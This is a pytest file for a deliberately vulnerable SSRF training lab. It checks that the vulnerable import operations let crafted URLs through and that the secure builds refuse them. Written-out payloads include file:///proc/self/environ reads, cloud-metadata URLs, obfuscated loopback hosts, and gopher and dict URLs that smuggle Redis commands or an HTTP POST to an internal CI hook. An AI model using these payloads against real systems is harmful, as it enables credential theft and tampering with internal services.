"""The imports service's operations, both builds: what each vulnerable implementation lets through (the quirk its
lab relies on, measured with the real engines on loopback) and that each secure implementation ends as `refused`."""
from __future__ import annotations

import json
import os
import time
import types

import pytest
from nexalink_common import httpd
from nexalink_worker.runtime import OpError

from worker import console, documents, runtime_files
from worker.ops import api_imports, data_imports, soap_services, sync

CTX = None
ACTOR = {"user": "maya.chen", "workspace": "larkspur"}


def refused(fn, params):
    with pytest.raises(OpError) as exc:
        fn(CTX, params, ACTOR)
    assert exc.value.kind == "refused", exc.value.kind
    assert exc.value.message == "We couldn't fetch that URL." or exc.value.message in ("Validation failed",
                                                                                         "Import failed")
    return exc.value


def error_of(fn, params) -> OpError:
    with pytest.raises(OpError) as exc:
        fn(CTX, params, ACTOR)
    return exc.value


# -- documents --------------------------------------------------------------------------------------------------------
def test_csv_rows_and_columns():
    doc = documents.read_csv(b"name,email\nAlex,alex@northwind-news.example\nBea,bea@harbor-weekly.example\n")
    assert doc["columns"] == ["name", "email"] and doc["row_count"] == 2
    assert doc["rows"][1] == {"name": "Bea", "email": "bea@harbor-weekly.example"}


def test_csv_refuses_web_pages_and_binary_with_a_readable_excerpt():
    with pytest.raises(documents.Unreadable) as exc:
        documents.read_csv(b"A=1\x00B=2\x00")
    assert exc.value.excerpt == "A=1\nB=2\n"
    with pytest.raises(documents.Unreadable) as exc:
        documents.read_csv(b"<!doctype html><h1>Config</h1>")
    assert "<h1>Config</h1>" in exc.value.excerpt


def test_json_records_and_tree():
    doc = documents.read_json(json.dumps({"links": [{"title": "A", "url": "http://a.example/"}]}).encode())
    assert doc["row_count"] == 1 and '"title": "A"' in doc["tree"]
    creds = documents.read_json(b'{"Code": "Success", "AccessKeyId": "ASIAEXAMPLE"}')
    assert creds["row_count"] == 0 and "ASIAEXAMPLE" in creds["tree"]
    with pytest.raises(documents.Unreadable) as exc:
        documents.read_json(b"nexalink-imports-svc")
    assert exc.value.excerpt == "nexalink-imports-svc"


def test_calendar_events():
    body = (b"BEGIN:VCALENDAR\r\nBEGIN:VEVENT\r\nSUMMARY:Partner sync\r\nDTSTART:20270108T100000Z\r\n"
            b"END:VEVENT\r\nEND:VCALENDAR\r\n")
    doc = documents.read_ics(body)
    assert doc["rows"] == [{"summary": "Partner sync", "starts": "2027-01-08 10:00", "ends": "", "location": ""}]
    with pytest.raises(documents.Unreadable) as exc:
        documents.read_ics(b"<p>vault password <code>x</code></p>")
    assert "vault password" in exc.value.excerpt


# -- runtime files and the console ----------------------------------------------------------------------------------
def test_runtime_files_hold_the_values_and_the_environment_only_names_them(runtime_dir):
    slots = {"imports.file.importer_ftp_password": "ftp-pw", "imports.file.sync_agent_token": "agent-tok",
             "imports.file.sync_redis_password": "redis-pw"}
    written = runtime_files.write_all(slots)
    assert len(written) == 3
    assert "FTP_PASSWORD=ftp-pw" in (runtime_dir / "importer.env").read_text()
    assert "SYNC_AGENT_TOKEN=agent-tok" in (runtime_dir / "sync-agent.env").read_text()
    assert "SYNC_REDIS_PASSWORD=redis-pw" in (runtime_dir / "sync-redis.env").read_text()
    assert oct((runtime_dir / "importer.env").stat().st_mode & 0o777) == "0o600"


def test_the_image_passes_the_file_paths_to_the_server_first():
    pass_env = os.environ.get("NEXALINK_PASS_ENV", "").split()
    assert pass_env[:3] == ["IMPORTER_CONFIG", "SYNC_AGENT_CONFIG", "SYNC_REDIS_CONFIG"]   # early in a 512-byte preview
    for name in pass_env[:3]:
        assert os.environ[name].startswith("/run/nexalink/")
    assert not {"SERVICE_KEY", "OBSERVER_TOKEN", "CONTROL_KEY"} & set(pass_env)


def _console(vault="vault-pw-123"):
    stub = types.SimpleNamespace(slots={"imports.console.sftp_vault_password": vault}, ops={"imports.csv": 1},
                                 started_at=time.time() - 90)
    srv = httpd.serve(console.app(stub), "127.0.0.1", 0)
    return srv, srv.server_address[1]


# -- FLT-04 ---------------------------------------------------------------------------------------------------------
@pytest.mark.parametrize("url", ["http://127.0.0.1:8004/", "http://localhost:8004/", "http://2130706433:8004/",
                                 "http://0x7f.1:8004/", "http://127.1:8004/", "http://127.0.0.1.:8004/",
                                 "http://[::1]:8004/", "http://[::ffff:127.0.0.1]:8004/", "http://imports:8004/",
                                 "http://cache.nexalink.internal/", "http://169.254.169.254/", "file:///etc/hosts"])
def test_flt04_check_refuses_the_plain_forms(url):
    assert data_imports._calendar_url_problem(url)


def test_flt04_percent_encoded_host_passes_the_check_and_urllib_connects_to_loopback():
    srv, port = _console()
    try:
        url = f"http://%31%32%37.0.0.1:{port}/"
        assert data_imports._calendar_url_problem(url) is None
        err = error_of(data_imports.calendar_import_vulnerable, {"url": url})
        assert err.kind == "unreadable" and "vault-pw-123" in err.detail["excerpt"]
        refused(data_imports.calendar_import_secure, {"url": url})
    finally:
        srv.shutdown()


def test_flt04_a_public_calendar_check_passes():
    assert data_imports._calendar_url_problem("http://files.partnerdrive.example/files/team-calendar.ics") is None


# -- SCH-01 ---------------------------------------------------------------------------------------------------------
def test_sch01_file_scheme_reads_the_environment_then_the_config_file(runtime_dir):
    err = error_of(data_imports.csv_import_vulnerable, {"url": "file:///proc/self/environ"})
    assert err.kind == "unreadable" and "IMPORTER_CONFIG=" in err.detail["excerpt"]
    runtime_files.write_all({"imports.file.importer_ftp_password": "ftp-secret-value"})
    doc = data_imports.csv_import_vulnerable(CTX, {"url": f"file://{runtime_dir / 'importer.env'}"}, ACTOR)
    assert any("FTP_PASSWORD=ftp-secret-value" in json.dumps(r) for r in doc["rows"])
    refused(data_imports.csv_import_secure, {"url": "file:///proc/self/environ"})


def test_sch01_network_urls_to_internal_hosts_are_refused_in_both_builds():
    assert error_of(data_imports.csv_import_vulnerable, {"url": "http://localhost/x.csv"}).kind == "invalid"
    assert error_of(data_imports.csv_import_vulnerable, {"url": "ftp://10.0.0.5/x.csv"}).kind == "invalid"
    refused(data_imports.csv_import_secure, {"url": "http://localhost/x.csv"})


# -- CLD-02 ---------------------------------------------------------------------------------------------------------
def test_cld02_pycurl_shows_the_json_tree_of_any_destination(http_server):
    port = http_server('{"Code": "Success", "AccessKeyId": "ASIAEXAMPLE", "SecretAccessKey": "x"}',
                       "text/plain")
    doc = data_imports.json_import_vulnerable(CTX, {"url": f"http://127.0.0.1:{port}/latest/meta-data/"}, ACTOR)
    assert "ASIAEXAMPLE" in doc["tree"] and doc["row_count"] == 0
    refused(data_imports.json_import_secure, {"url": "http://169.254.169.254/latest/meta-data/iam/"})
    refused(data_imports.json_import_secure, {"url": f"http://127.0.0.1:{port}/"})


# -- SCH-02 and REST-08: gopher and dict reach a Redis-like listener ------------------------------------------------
def test_sch02_gopher_carries_crlf_to_the_cache(tcp_server):
    port, received, done = tcp_server(b"+OK\r\n+OK\r\n")
    url = f"gopher://127.0.0.1:{port}/_SET%20nexalink.flags.larkspur.retention_override%201%0D%0AQUIT%0D%0A"
    out = sync.sync_preview_vulnerable(CTX, {"url": url}, ACTOR)
    done.wait(3)
    assert b"SET nexalink.flags.larkspur.retention_override 1\r\nQUIT\r\n" in bytes(received)
    assert out["preview"].startswith("+OK")
    assert error_of(sync.sync_preview_vulnerable, {"url": "file:///etc/hosts"}).kind == "invalid"
    refused(sync.sync_preview_secure, {"url": url})


def test_upper_case_gopher_also_carries_crlf(tcp_server):
    port, received, done = tcp_server()
    sync.sync_preview_vulnerable(CTX, {"url": f"GOPHER://127.0.0.1:{port}/_PING%0D%0AQUIT%0D%0A"}, ACTOR)
    done.wait(3)
    assert b"PING\r\nQUIT\r\n" in bytes(received)


def test_rest08_dict_sends_one_command(tcp_server):
    port, received, done = tcp_server(b"-ERR unknown\r\n+OK\r\n+OK\r\n")
    url = f"dict://127.0.0.1:{port}/SET:nexalink.quota.larkspur.imports:5000"
    sync.api_sync_source_vulnerable(CTX, {"url": url}, ACTOR)
    done.wait(3)
    assert b"SET nexalink.quota.larkspur.imports 5000\r\n" in bytes(received)
    refused(sync.api_sync_source_secure, {"url": url})


# -- REST-INS-03 ----------------------------------------------------------------------------------------------------
def test_rest_ins03_upper_case_file_scheme_passes_the_v1_check(runtime_dir):
    assert error_of(sync.v1_sync_source_vulnerable, {"url": "file:///proc/self/environ"}).kind == "invalid"
    out = sync.v1_sync_source_vulnerable(CTX, {"url": "FILE:///proc/self/environ"}, ACTOR)
    assert "PYTHONPATH=" in out["preview"] and "\n" in out["preview"]
    runtime_files.write_all({"imports.file.sync_redis_password": "redis-secret"})
    out = sync.v1_sync_source_vulnerable(CTX, {"url": f"FILE://{runtime_dir / 'sync-redis.env'}"}, ACTOR)
    assert "SYNC_REDIS_PASSWORD=redis-secret" in out["preview"]
    refused(sync.v1_sync_source_secure, {"url": "FILE:///proc/self/environ"})


def test_rest_ins03_gopher_auth_and_get(tcp_server):
    port, received, done = tcp_server(b"+OK\r\n$4\r\nkey1\r\n+OK\r\n")
    url = (f"gopher://127.0.0.1:{port}/_AUTH%20sync%20pw%0D%0AGET%20nexalink.vault.larkspur.export_key"
           "%0D%0AQUIT%0D%0A")
    out = sync.v1_sync_source_vulnerable(CTX, {"url": url}, ACTOR)
    done.wait(3)
    assert b"AUTH sync pw\r\nGET nexalink.vault.larkspur.export_key\r\n" in bytes(received)
    assert "key1" in out["preview"]


# -- GQL-INS-02 -----------------------------------------------------------------------------------------------------
def test_gql_ins02_gopher_sends_a_whole_http_post(tcp_server):
    port, received, done = tcp_server(b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\n{}")
    body = '{"url":"http://t1.cb.oast.test/"}'
    raw = (f"POST /api/hooks/test HTTP/1.1\r\nHost: ci.nexalink.internal:8080\r\nContent-Type: application/json\r\n"
           f"Content-Length: {len(body)}\r\nConnection: close\r\n\r\n{body}")
    from urllib.parse import quote
    out = sync.beta_preview_vulnerable(CTX, {"url": f"gopher://127.0.0.1:{port}/_" + quote(raw, safe="")}, ACTOR)
    done.wait(3)
    assert out == {"ok": True}
    assert bytes(received).startswith(b"POST /api/hooks/test HTTP/1.1\r\n") and body.encode() in bytes(received)
    refused(sync.beta_preview_secure, {"url": f"gopher://127.0.0.1:{port}/_x"})
    refused(sync.beta_preview_secure, {"url": "http://ci.nexalink.internal:8080/api/hooks/test"})


def test_connect_ci_passes_the_passphrase_through(http_server, monkeypatch):
    port = http_server('{"connected":true,"integration":"hooks","server":"ci.nexalink.internal",'
                       '"release_vault_passphrase":"vault-phrase"}', "application/json")
    monkeypatch.setattr(sync, "CI_CONNECT_URL", f"http://127.0.0.1:{port}/api/integrations/connect")
    out = sync.beta_connect_ci_vulnerable(CTX, {"token": "hook-token"}, ACTOR)
    assert out["release_vault_passphrase"] == "vault-phrase"
    assert sync.beta_connect_ci_secure(CTX, {"token": "hook-token"}, ACTOR) == out
    bad = http_server('{"error":"invalid token"}', "application/json", 401)
    monkeypatch.setattr(sync, "CI_CONNECT_URL", f"http://127.0.0.1:{bad}/api/integrations/connect")
    assert error_of(sync.beta_connect_ci_vulnerable, {"token": "nope"}).kind == "rejected"


# -- REST-04 --------------------------------------------------------------------------------------------------------
def test_rest04_libcurl_reaches_a_hex_dotted_address(http_server):
    port = http_server("<html><main><code>legacy-sftp-key</code></main></html>", "text/html")
    err = error_of(api_imports.xml_import_vulnerable, {"source": f"http://0x7f.0x0.0x0.0x1:{port}/legacy/sftp"})
    assert err.kind == "unreadable" and "legacy-sftp-key" in err.detail["excerpt"]
    refused(api_imports.xml_import_secure, {"source": f"http://0x7f.0x0.0x0.0x1:{port}/legacy/sftp"})


# -- GQL-08 ---------------------------------------------------------------------------------------------------------
def test_gql08_curl_transport_reads_files_and_http_does_not(runtime_dir):
    runtime_files.write_all({"imports.file.sync_agent_token": "agent-secret"})
    env = error_of(api_imports.import_source_vulnerable,
                   {"location": "file:///proc/self/environ", "transport": "CURL"})
    assert "SYNC_AGENT_CONFIG=" in env.detail["excerpt"]
    agent = api_imports.import_source_vulnerable(
        CTX, {"location": f"file://{runtime_dir / 'sync-agent.env'}", "transport": "CURL"}, ACTOR)
    assert "SYNC_AGENT_TOKEN=agent-secret" in agent["preview"]
    refused(api_imports.import_source_vulnerable, {"location": "file:///proc/self/environ", "transport": "HTTP"})
    refused(api_imports.import_source_secure, {"location": "file:///proc/self/environ", "transport": "CURL"})


# -- SOAP-01 --------------------------------------------------------------------------------------------------------
def test_soap01_fetch_resource_reads_internal_status(http_server):
    port = http_server('{"replication": {"replication_key": "rep-key"}}', "application/json")
    out = soap_services.fetch_resource_vulnerable(CTX, {"url": f"http://127.0.0.1:{port}/_internal/status"}, ACTOR)
    assert out["status"] == 200 and "rep-key" in out["content"]
    refused(soap_services.fetch_resource_secure, {"url": f"http://127.0.0.1:{port}/_internal/status"})


# -- SOAP-08 --------------------------------------------------------------------------------------------------------
def test_soap08_only_the_first_source_is_validated(tcp_server):
    port, received, done = tcp_server()
    later = f"gopher://127.0.0.1:{port}/_SET%20nexalink.flags.larkspur.priority_support%201%0D%0AQUIT%0D%0A"
    assert error_of(soap_services.import_batch_vulnerable, {"sources": [later]}).kind == "invalid"
    out = soap_services.import_batch_vulnerable(
        CTX, {"sources": ["http://files.partnerdrive.example/files/contacts.csv", later]}, ACTOR)
    done.wait(3)
    assert b"SET nexalink.flags.larkspur.priority_support 1\r\n" in bytes(received)
    assert [r["status"] for r in out["results"]] == ["failed", "unreadable"]
    refused(soap_services.import_batch_secure,
            {"sources": ["http://files.partnerdrive.example/files/contacts.csv", later]})


# -- SOAP-VH-04 -----------------------------------------------------------------------------------------------------
def test_soap_vh04_fault_string_follows_the_error_class(http_server, closed_port):
    port = http_server("<h1>Treasury</h1>", "text/html")
    closed = error_of(soap_services.validate_source_vulnerable, {"url": f"http://127.0.0.1:{closed_port}/"})
    open_ = error_of(soap_services.validate_source_vulnerable, {"url": f"http://127.0.0.1:{port}/"})
    assert closed.message == "Validation failed (Could not connect to server)"
    assert open_.message == "Validation failed (Not a CSV or JSON document)"
    secure = {refused(soap_services.validate_source_secure, {"url": f"http://127.0.0.1:{p}/"}).message
              for p in (closed_port, port)}
    assert secure == {"Validation failed"}
    refused(soap_services.import_source_secure, {"url": f"http://127.0.0.1:{port}/"})
    assert error_of(soap_services.import_source_vulnerable, {"url": f"http://127.0.0.1:{port}/"}).kind == "unreadable"


def test_every_op_is_registered_once_with_its_lab():
    calls = []
    stub = types.SimpleNamespace(lab_op=lambda *a: calls.append(a), baseline_op=lambda *a: calls.append(a))
    for mod in (data_imports, sync, api_imports, soap_services):
        mod.register(stub)
    labs = {c[1] for c in calls if len(c) == 4}
    assert labs == {"cld-02-role-credentials", "flt-04-percent-encoded-host", "sch-01-file-scheme",
                    "sch-02-gopher-redis", "rest-04-xml-branch", "rest-08-typed-source-dict",
                    "soap-01-hidden-operation", "soap-08-batch-sources", "gql-08-suggested-transport",
                    "soap-vh-04-fault-oracle", "rest-ins-03-sync-vault", "gql-ins-02-ci-hook"}
    names = [c[0] for c in calls]
    assert len(names) == len(set(names)) == 15
